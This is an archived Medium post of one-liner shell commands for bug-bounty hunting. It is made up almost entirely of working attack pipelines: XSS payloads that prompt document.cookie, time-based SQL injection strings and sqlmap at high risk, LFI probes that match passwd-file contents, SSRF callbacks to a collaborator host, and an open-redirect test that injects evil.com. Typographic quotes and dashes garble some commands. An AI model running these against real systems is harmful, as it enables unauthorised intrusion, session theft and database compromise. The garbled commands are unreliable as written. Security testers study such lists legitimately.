# Powerful One-Liner commands for Ethical Hacking & Bug Hunting

- **Source URL:** https://medium.com/@BugRey/powerful-one-liner-commands-for-ethical-hacking-bug-hunting-dd33fd2aaa09?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250501114109/https://medium.com/@BugRey/powerful-one-liner-commands-for-ethical-hacking-bug-hunting-dd33fd2aaa09
- **Fetched:** 2026-12-22
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9384 (id 9384)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Powerful One-Liner commands for Ethical Hacking & Bug Hunting

A curated list of powerful one-liners for bug bounty hunting. Speed up your recon and exploitation with simple, efficient terminal commands.

# XSS

cat params.txt | grep “=” | qsreplace “>\<img src/onerror=prompt(document.cookie)>” | httpx -silent -nc -mc 200 -mr “vuln”| freq

cat params.txt | grep “=” | httpx -silent -H “X-Forwarded-Host: ‘google.com”>\<img src/onerror=prompt(document.cookie)>” -nc -mc 200 -mr “vuln”| freq

cat params.txt| gf xss | grep “=” | dedupe | httpx-toolkit -silent -paths xss\_wordlist.txt -threads 100 -random-agent -x GET,POST -status-code -nc -mc 200 -mr “vuln” | freq

cat params.txt | grep “=” | httpx-toolkit -silent -paths xss\_wordlist.txt -threads 100 -random-agent -x GET,POST -status-code -nc -mc 200 -mr “vuln” | freq

cat params.txt | grep “=” | uro | dalfox pipe — deep-domxss — multicast — blind [http://link](http://link) xss hunter

gospider -S params-target.txt -c 10 -d 5 — blacklist “.(jpg|jpeg|gif|css|tif|tiff|png|ttf|woff|woff2|ico|pdf|svg|txt)” — other-source | grep -e “code-200” | awk ‘{print $5}’| grep “=” |gf xss | qsreplace -a | dalfox pipe | tee OUT.txt

# Local File Inclusion

cat allurls.txt |gf lfi | grep “=” | dedupe | httpx-toolkit -silent -paths lfi\_wordlist.txt -threads 100 -random-agent -x GET,POST -status-code -follow-redirects -mc 200 -mr “root:\[x\*\]:0:0:”

cat allurls.txt | gf lfi | dedupe | httpx-toolkit -silent -paths lfi\_wordlist.txt -threads 100 -random-agent -x GET,POST -status-code -follow-redirects -mc 200 -mr “root:\[x\*\]:0:0:” | nuclei -tags Lfi

cat allurls.txt | gf lfi | nuclei -tags Lfi -c 30

# SQL Injection

cat params.txt | gau — blacklist ttf,woff,svg,png | sort -u | gf sqli >gf\_sqli.txt; sqlmap -m gf\_sqli.txt — batch — risk 3 — random-agent | tee -a sqli\_report.txt

cat subdomain.txt | httpx -silent -H “X-Forwarded-For: ‘XOR(if(now()=sysdate(),sleep(13),0))OR” -rt -timeout 20 -mrt ‘>13’

cat params.txt | sed ‘s/=/=(CASE%20WHEN%20(888=888)%20THEN%20SLEEP(5)%20ELSE%20888%20END)/g’ | xargs -I{} bash -c ‘echo -e “\ntarget : {}\n” && time curl “‘{}’”’

# SSRF

cat params.txt | grep “=” | qsreplace “burpcollaborator\_link” >> tmp-ssrf.txt; httpx -silent -l tmp-ssrf.txt -fr

cat params.txt | gf ssrf | sort -u |anew | httpx | qsreplace ‘burpcollaborator\_link’ | xargs -I % -P 25 sh -c ‘curl -ks “%” 2>&1 | grep “compute.internal” && echo “SSRF VULN! %”’

# Open-redirect

waybackurls target.com | grep -a -i \=http | qsreplace ‘[http://evil.com'](http://evil.com') | while read host do;do curl -s -L $host -I| grep “[http://evil.com](http://evil.com)" && echo -e “$host \033\[0;31mVulnerable\n” ;done

cat subs.txt| waybackurls | gf redirect | qsreplace ‘[http://example.com'](http://example.com') | httpx -fr -title -match-string ‘Example Domain’
